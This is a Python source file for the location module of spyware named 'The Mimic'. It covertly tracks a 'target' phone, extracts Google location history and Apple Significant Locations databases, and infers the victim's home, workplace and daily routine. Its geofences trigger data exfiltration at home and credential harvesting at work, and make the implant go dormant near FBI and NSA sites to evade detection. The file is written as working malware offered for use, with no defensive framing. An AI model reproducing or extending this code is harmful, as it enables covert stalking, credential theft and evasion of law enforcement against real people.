"""
The Mimic — GPS & Location Intelligence Module
Real-time GPS, WiFi BSSID triangulation, cell tower logging,
geofencing engine, movement pattern learning, and location
history extraction.

Location data feeds directly into the behavioral envelope:
- Learn where the target goes and when
- Only operate in expected locations
- Go dormant near government/law enforcement buildings
- Trigger specific harvesting at work vs home vs transit
"""
import os
import sys
import json
import time
import math
import threading
import subprocess
import sqlite3
from datetime import datetime, timedelta
from collections import defaultdict
from pathlib import Path


# ============================================================
# LOCATION DATA STRUCTURES
# ============================================================

class LocationPoint:
    """Single location measurement with metadata."""

    def __init__(self, lat, lon, accuracy=0, altitude=0,
                 speed=0, bearing=0, source="gps", timestamp=None):
        self.lat = lat
        self.lon = lon
        self.accuracy = accuracy  # meters
        self.altitude = altitude  # meters
        self.speed = speed        # m/s
        self.bearing = bearing    # degrees
        self.source = source      # gps, wifi, cell, fused
        self.timestamp = timestamp or time.time()

    def distance_to(self, other):
        """Haversine distance in meters."""
        R = 6371000  # Earth radius in meters
        lat1, lat2 = math.radians(self.lat), math.radians(other.lat)
        dlat = math.radians(other.lat - self.lat)
        dlon = math.radians(other.lon - self.lon)
        a = (math.sin(dlat / 2) ** 2 +
             math.cos(lat1) * math.cos(lat2) * math.sin(dlon / 2) ** 2)
        c = 2 * math.atan2(math.sqrt(a), math.sqrt(1 - a))
        return R * c

    def to_dict(self):
        return {
            "lat": self.lat, "lon": self.lon,
            "accuracy": self.accuracy, "altitude": self.altitude,
            "speed": self.speed, "bearing": self.bearing,
            "source": self.source, "timestamp": self.timestamp,
        }

    @classmethod
    def from_dict(cls, d):
        return cls(**d)


class Geofence:
    """Circular geofence with trigger actions."""

    def __init__(self, name, lat, lon, radius_m, action="alert",
                 trigger="enter", metadata=None):
        self.name = name
        self.center = LocationPoint(lat, lon)
        self.radius = radius_m
        self.action = action      # alert, dormant, harvest, exfil, activate
        self.trigger = trigger    # enter, exit, dwell
        self.metadata = metadata or {}
        self.inside = False
        self.enter_time = None

    def check(self, point):
        """Check if point triggers this geofence. Returns action or None."""
        dist = self.center.distance_to(point)
        was_inside = self.inside
        self.inside = dist <= self.radius

        if self.trigger == "enter" and self.inside and not was_inside:
            self.enter_time = time.time()
            return self.action
        elif self.trigger == "exit" and not self.inside and was_inside:
            self.enter_time = None
            return self.action
        elif self.trigger == "dwell" and self.inside:
            dwell_threshold = self.metadata.get("dwell_seconds", 300)
            if self.enter_time and (time.time() - self.enter_time) > dwell_threshold:
                return self.action

        return None

    def to_dict(self):
        return {
            "name": self.name,
            "lat": self.center.lat, "lon": self.center.lon,
            "radius": self.radius, "action": self.action,
            "trigger": self.trigger, "metadata": self.metadata,
        }


# ============================================================
# LOCATION PROVIDERS — Platform-specific implementations
# ============================================================

class AndroidLocationProvider:
    """
    Android location access via multiple methods:
    1. GPS hardware (high accuracy, high power)
    2. Network/WiFi (medium accuracy, low power)
    3. Fused location (Google Play Services)
    4. Cell tower triangulation
    5. WiFi BSSID geolocation
    """

    def __init__(self):
        self._last_location = None
        self._tracking = False
        self._track_thread = None
        self._track_interval = 60  # seconds
        self._history = []

    def get_current_location(self):
        """Get current location using best available method."""
        # Method 1: Android location CLI (requires appropriate permissions)
        loc = self._get_from_dumpsys()
        if loc:
            return loc

        # Method 2: WiFi BSSID geolocation
        loc = self._get_from_wifi()
        if loc:
            return loc

        # Method 3: Cell tower (basic)
        loc = self._get_from_cell()
        if loc:
            return loc

        return self._last_location

    def _get_from_dumpsys(self):
        """Extract location from Android location service dump."""
        try:
            result = subprocess.run(
                ["dumpsys", "location"],
                capture_output=True, text=True, timeout=5
            )
            output = result.stdout

            # Parse last known location
            for line in output.splitlines():
                if "last location=" in line.lower() or "Location[" in line:
                    # Format: Location[gps 32.123456,-97.654321 ...
                    import re
                    match = re.search(
                        r'Location\[(\w+)\s+([-\d.]+),([-\d.]+)\s+'
                        r'hAcc=([\d.]+).*?alt=([-\d.]+).*?speed=([\d.]+)',
                        line
                    )
                    if match:
                        loc = LocationPoint(
                            lat=float(match.group(2)),
                            lon=float(match.group(3)),
                            accuracy=float(match.group(4)),
                            altitude=float(match.group(5)),
                            speed=float(match.group(6)),
                            source=match.group(1),
                        )
                        self._last_location = loc
                        return loc

                    # Simpler format
                    match = re.search(r'([-\d.]+),([-\d.]+)', line)
                    if match:
                        loc = LocationPoint(
                            lat=float(match.group(1)),
                            lon=float(match.group(2)),
                            source="dumpsys",
                        )
                        self._last_location = loc
                        return loc

        except Exception:
            pass
        return None

    def _get_from_wifi(self):
        """
        WiFi-based geolocation using BSSID scanning.
        Queries available WiFi networks and estimates position
        from known BSSID locations (requires internet for lookup).
        """
        try:
            # Scan WiFi networks
            result = subprocess.run(
                ["cmd", "wifi", "list"],  # Android-specific
                capture_output=True, text=True, timeout=10
            )
            bssids = []
            import re
            for line in result.stdout.splitlines():
                match = re.search(r'([0-9a-fA-F:]{17})\s+(-?\d+)', line)
                if match:
                    bssids.append({
                        "macAddress": match.group(1),
                        "signalStrength": int(match.group(2)),
                    })

            if bssids:
                # Could query Google Geolocation API or Mozilla Location Service
                # For now, return None (requires API key)
                pass

        except Exception:
            pass
        return None

    def _get_from_cell(self):
        """Get location from cell tower information."""
        try:
            result = subprocess.run(
                ["dumpsys", "telephony.registry"],
                capture_output=True, text=True, timeout=5
            )
            # Parse cell tower info (MCC, MNC, LAC, CID)
            import re
            for line in result.stdout.splitlines():
                match = re.search(
                    r'mCid=(\d+).*?mLac=(\d+).*?mMcc=(\d+).*?mMnc=(\d+)',
                    line
                )
                if match:
                    cid = int(match.group(1))
                    lac = int(match.group(2))
                    mcc = int(match.group(3))
                    mnc = int(match.group(4))
                    # Cell tower info stored for later geolocation lookup
                    return None  # Would need cell tower DB for coordinates

        except Exception:
            pass
        return None

    def start_tracking(self, interval=60):
        """Start continuous location tracking."""
        self._tracking = True
        self._track_interval = interval
        self._track_thread = threading.Thread(
            target=self._tracking_loop, daemon=True
        )
        self._track_thread.start()

    def stop_tracking(self):
        """Stop continuous tracking."""
        self._tracking = False

    def _tracking_loop(self):
        while self._tracking:
            loc = self.get_current_location()
            if loc:
                self._history.append(loc)
                # Keep last 10000 points
                if len(self._history) > 10000:
                    self._history = self._history[-5000:]
            time.sleep(self._track_interval)

    def get_history(self, since=None):
        """Get location history, optionally filtered by time."""
        if since is None:
            return self._history
        return [p for p in self._history if p.timestamp >= since]

    def extract_google_location_history(self):
        """
        Extract Google location history from on-device databases.
        Requires storage access.
        """
        locations = []
        # Google location history DB paths
        db_paths = [
            "/data/data/com.google.android.gms/databases/herrevad",
            "/data/data/com.google.android.gms/databases/location_history.db",
        ]
        for db_path in db_paths:
            try:
                if not os.path.exists(db_path):
                    continue
                conn = sqlite3.connect(db_path)
                c = conn.cursor()
                # Try common table names
                for table in ["LocationHistory", "locations", "location_data"]:
                    try:
                        c.execute(f"SELECT latitude, longitude, timestamp FROM {table} ORDER BY timestamp DESC LIMIT 10000")
                        for row in c.fetchall():
                            lat, lon, ts = row
                            # Google stores lat/lon as E7 integers
                            if abs(lat) > 1000:
                                lat /= 1e7
                                lon /= 1e7
                            locations.append(LocationPoint(
                                lat=lat, lon=lon, source="google_history",
                                timestamp=ts / 1000 if ts > 1e12 else ts
                            ))
                    except Exception:
                        continue
                conn.close()
            except Exception:
                continue

        return locations


class IOSLocationProvider:
    """
    iOS location access methods:
    1. CoreLocation framework (requires exploit/root for background access)
    2. Location history extraction from on-device databases
    3. WiFi-based positioning
    """

    def __init__(self):
        self._last_location = None
        self._tracking = False
        self._track_thread = None
        self._history = []

    def get_current_location(self):
        """Get current location on iOS."""
        # On jailbroken devices, CoreLocation can be called directly
        # On exploited devices, location comes from the exploit chain's
        # access to locationd daemon
        loc = self._get_from_cache()
        if loc:
            return loc
        return self._last_location

    def _get_from_cache(self):
        """Extract cached location from iOS location databases."""
        db_paths = [
            "/var/mobile/Library/Caches/com.apple.routined/Cache.sqlite",
            "/private/var/mobile/Library/Caches/com.apple.routined/Local.sqlite",
            "/var/root/Library/Caches/locationd/consolidated.db",
        ]
        for db_path in db_paths:
            try:
                if not os.path.exists(db_path):
                    continue
                conn = sqlite3.connect(db_path)
                c = conn.cursor()
                # routined stores significant locations
                try:
                    c.execute("""
                        SELECT ZLATITUDE, ZLONGITUDE, ZTIMESTAMP
                        FROM ZRTLEARNEDLOCATIONOFINTERESTVISITMO
                        ORDER BY ZTIMESTAMP DESC LIMIT 1
                    """)
                    row = c.fetchone()
                    if row:
                        # Core Data timestamps: seconds since 2001-01-01
                        cd_epoch = 978307200
                        loc = LocationPoint(
                            lat=row[0], lon=row[1],
                            source="ios_routined",
                            timestamp=row[2] + cd_epoch
                        )
                        self._last_location = loc
                        conn.close()
                        return loc
                except Exception:
                    pass
                conn.close()
            except Exception:
                continue
        return None

    def extract_significant_locations(self):
        """
        Extract Apple's 'Significant Locations' database.
        This is the crown jewel — Apple logs every place the user visits
        with timestamps, even if they haven't opened Maps.
        """
        locations = []
        db_path = "/private/var/mobile/Library/Caches/com.apple.routined/Local.sqlite"
        try:
            if not os.path.exists(db_path):
                return locations
            conn = sqlite3.connect(db_path)
            c = conn.cursor()
            cd_epoch = 978307200

            # Significant locations
            try:
                c.execute("""
                    SELECT ZLATITUDE, ZLONGITUDE, ZENTRYDATE, ZEXITDATE
                    FROM ZRTLEARNEDLOCATIONOFINTERESTVISITMO
                    ORDER BY ZENTRYDATE DESC LIMIT 10000
                """)
                for row in c.fetchall():
                    locations.append({
                        "lat": row[0], "lon": row[1],
                        "entry": row[2] + cd_epoch if row[2] else None,
                        "exit": row[3] + cd_epoch if row[3] else None,
                        "source": "significant_locations",
                    })
            except Exception:
                pass

            conn.close()
        except Exception:
            pass

        return locations

    def start_tracking(self, interval=60):
        self._tracking = True
        self._track_thread = threading.Thread(
            target=self._tracking_loop, daemon=True
        )
        self._track_thread.start()

    def stop_tracking(self):
        self._tracking = False

    def _tracking_loop(self):
        while self._tracking:
            loc = self.get_current_location()
            if loc:
                self._history.append(loc)
                if len(self._history) > 10000:
                    self._history = self._history[-5000:]
            time.sleep(60)

    def get_history(self, since=None):
        if since is None:
            return self._history
        return [p for p in self._history if p.timestamp >= since]


# ============================================================
# GEOFENCING ENGINE
# ============================================================

class GeofenceEngine:
    """
    Geofencing engine for operational triggers.
    Fences can trigger: harvesting, quiet mode, exfil, alerts.
    """

    def __init__(self):
        self.fences = []
        self._callbacks = {}  # action -> callback function
        self._lock = threading.Lock()

    def add_fence(self, fence):
        with self._lock:
            self.fences.append(fence)

    def remove_fence(self, name):
        with self._lock:
            self.fences = [f for f in self.fences if f.name != name]

    def register_action(self, action, callback):
        """Register callback for a geofence action."""
        self._callbacks[action] = callback

    def check_location(self, point):
        """Check all geofences against current location."""
        triggered = []
        with self._lock:
            for fence in self.fences:
                action = fence.check(point)
                if action:
                    triggered.append((fence.name, action))
                    if action in self._callbacks:
                        self._callbacks[action](fence, point)
        return triggered

    def add_default_fences(self):
        """
        Add operational default geofences.
        These encode tactical decisions about when/where to operate.
        """
        # Go dormant near FBI headquarters
        self.add_fence(Geofence(
            "fbi_hq", 38.8977, -77.0365, 2000,
            action="dormant", trigger="enter"
        ))
        # Go dormant near NSA
        self.add_fence(Geofence(
            "nsa_ft_meade", 39.1090, -76.7718, 3000,
            action="dormant", trigger="enter"
        ))
        # Go dormant near any detected police station
        # (These would be populated dynamically from map data)


# ============================================================
# MOVEMENT PATTERN ANALYSIS
# ============================================================

class MovementAnalyzer:
    """
    Analyze movement patterns to build behavioral model.
    Learn: home location, work location, commute route,
    regular destinations, daily schedule by location.
    """

    def __init__(self):
        self.clusters = []       # Identified significant locations
        self.home = None         # Detected home location
        self.work = None         # Detected work location
        self.daily_pattern = defaultdict(list)  # hour -> [cluster_idx]

    def analyze_history(self, points, min_dwell=1800):
        """
        Cluster location history into significant locations.
        min_dwell: minimum time (seconds) to consider a location significant
        """
        if not points:
            return

        # Simple spatial clustering (DBSCAN-like without sklearn)
        clusters = []
        visited = set()

        for i, point in enumerate(points):
            if i in visited:
                continue

            # Find all nearby points
            cluster = [point]
            visited.add(i)
            for j, other in enumerate(points):
                if j in visited:
                    continue
                if point.distance_to(other) < 100:  # 100m radius
                    cluster.append(other)
                    visited.add(j)

            if len(cluster) >= 3:  # Minimum cluster size
                # Calculate centroid
                avg_lat = sum(p.lat for p in cluster) / len(cluster)
                avg_lon = sum(p.lon for p in cluster) / len(cluster)

                # Calculate dwell time
                timestamps = sorted(p.timestamp for p in cluster)
                dwell = timestamps[-1] - timestamps[0] if len(timestamps) > 1 else 0

                if dwell >= min_dwell:
                    clusters.append({
                        "centroid": LocationPoint(avg_lat, avg_lon, source="cluster"),
                        "point_count": len(cluster),
                        "total_dwell": dwell,
                        "hours": [
                            datetime.fromtimestamp(p.timestamp).hour
                            for p in cluster
                        ],
                    })

        self.clusters = clusters
        self._identify_home_work()
        self._build_daily_pattern()

    def _identify_home_work(self):
        """
        Home: where the target spends most time between 22:00-06:00
        Work: where the target spends most time between 09:00-17:00
        """
        night_clusters = []
        day_clusters = []

        for i, cluster in enumerate(self.clusters):
            night_hours = sum(1 for h in cluster["hours"] if h >= 22 or h < 6)
            day_hours = sum(1 for h in cluster["hours"] if 9 <= h < 17)

            if night_hours > 0:
                night_clusters.append((night_hours, i))
            if day_hours > 0:
                day_clusters.append((day_hours, i))

        if night_clusters:
            night_clusters.sort(reverse=True)
            self.home = self.clusters[night_clusters[0][1]]["centroid"]

        if day_clusters:
            day_clusters.sort(reverse=True)
            work_idx = day_clusters[0][1]
            # Make sure work isn't the same as home
            if self.home:
                work_loc = self.clusters[work_idx]["centroid"]
                if self.home.distance_to(work_loc) > 500:
                    self.work = work_loc
                elif len(day_clusters) > 1:
                    self.work = self.clusters[day_clusters[1][1]]["centroid"]
            else:
                self.work = self.clusters[work_idx]["centroid"]

    def _build_daily_pattern(self):
        """Build hour-by-location pattern."""
        for i, cluster in enumerate(self.clusters):
            for hour in cluster["hours"]:
                self.daily_pattern[hour].append(i)

    def is_at_expected_location(self, point, tolerance_m=500):
        """Check if current location matches expected pattern for this hour."""
        hour = datetime.now().hour
        expected_clusters = self.daily_pattern.get(hour, [])

        if not expected_clusters:
            return True  # No data = can't say it's unexpected

        for idx in expected_clusters:
            if idx < len(self.clusters):
                centroid = self.clusters[idx]["centroid"]
                if point.distance_to(centroid) <= tolerance_m:
                    return True

        return False

    def get_summary(self):
        """Return movement intelligence summary."""
        return {
            "num_significant_locations": len(self.clusters),
            "home": self.home.to_dict() if self.home else None,
            "work": self.work.to_dict() if self.work else None,
            "daily_pattern": {
                str(h): len(c) for h, c in self.daily_pattern.items()
            },
            "clusters": [
                {
                    "lat": c["centroid"].lat,
                    "lon": c["centroid"].lon,
                    "points": c["point_count"],
                    "dwell_hours": c["total_dwell"] / 3600,
                }
                for c in self.clusters
            ],
        }


# ============================================================
# GPS MANAGER — Unified interface
# ============================================================

class GPSManager:
    """
    Unified GPS management for The Mimic.
    Handles: real-time tracking, history extraction, geofencing,
    movement analysis, and integration with behavioral envelope.
    """

    def __init__(self, platform="android"):
        self.platform = platform
        if platform == "android":
            self.provider = AndroidLocationProvider()
        elif platform == "ios":
            self.provider = IOSLocationProvider()
        else:
            self.provider = None

        self.geofence_engine = GeofenceEngine()
        self.movement = MovementAnalyzer()
        self._continuous = False
        self._continuous_thread = None
        self._callbacks = []  # (callback_fn, min_distance_m)
        self._last_reported = None

    def get_location(self):
        """Get current location."""
        if self.provider:
            return self.provider.get_current_location()
        return None

    def start_continuous(self, interval=60, callback=None, min_distance=10):
        """
        Start continuous GPS tracking.
        callback: called with each new LocationPoint
        min_distance: minimum movement (meters) to trigger callback
        """
        if callback:
            self._callbacks.append((callback, min_distance))

        if self._continuous:
            return  # Already running

        self._continuous = True
        self.provider.start_tracking(interval)
        self._continuous_thread = threading.Thread(
            target=self._continuous_loop, args=(interval,), daemon=True
        )
        self._continuous_thread.start()

    def stop_continuous(self):
        """Stop continuous tracking."""
        self._continuous = False
        if self.provider:
            self.provider.stop_tracking()

    def _continuous_loop(self, interval):
        """Main continuous tracking loop with geofence checks."""
        while self._continuous:
            loc = self.get_location()
            if loc:
                # Check geofences
                triggered = self.geofence_engine.check_location(loc)

                # Notify callbacks if moved enough
                for callback, min_dist in self._callbacks:
                    if self._last_reported is None or \
                       loc.distance_to(self._last_reported) >= min_dist:
                        try:
                            callback(loc, triggered)
                        except Exception:
                            pass

                self._last_reported = loc

            time.sleep(interval)

    def extract_history(self):
        """Extract all available location history from device."""
        history = []

        if self.platform == "android":
            # Google location history
            google_hist = self.provider.extract_google_location_history()
            history.extend(google_hist)

        elif self.platform == "ios":
            # Apple significant locations
            sig_locs = self.provider.extract_significant_locations()
            for loc in sig_locs:
                history.append(LocationPoint(
                    lat=loc["lat"], lon=loc["lon"],
                    source="significant_locations",
                    timestamp=loc.get("entry", time.time())
                ))

        # Also include our own tracking history
        if self.provider:
            history.extend(self.provider.get_history())

        return history

    def analyze_patterns(self):
        """Run movement analysis on all available history."""
        history = self.extract_history()
        self.movement.analyze_history(history)
        return self.movement.get_summary()

    def setup_operational_fences(self, home=None, work=None):
        """
        Set up geofences based on analyzed patterns.
        Auto-detects home/work if not provided.
        """
        if not home and self.movement.home:
            home = self.movement.home
        if not work and self.movement.work:
            work = self.movement.work

        if home:
            # Only exfil on home WiFi (trusted network)
            self.geofence_engine.add_fence(Geofence(
                "home", home.lat, home.lon, 200,
                action="exfil", trigger="enter"
            ))

        if work:
            # Activate credential harvesting at work
            self.geofence_engine.add_fence(Geofence(
                "work", work.lat, work.lon, 300,
                action="harvest", trigger="dwell",
                metadata={"dwell_seconds": 600}
            ))

        # Add default high-risk location fences
        self.geofence_engine.add_default_fences()

    def get_full_report(self):
        """Generate comprehensive location intelligence report."""
        current = self.get_location()
        history = self.extract_history()
        patterns = self.movement.get_summary()

        return {
            "current_location": current.to_dict() if current else None,
            "history_points": len(history),
            "patterns": patterns,
            "active_geofences": [f.to_dict() for f in self.geofence_engine.fences],
            "platform": self.platform,
            "timestamp": time.time(),
        }
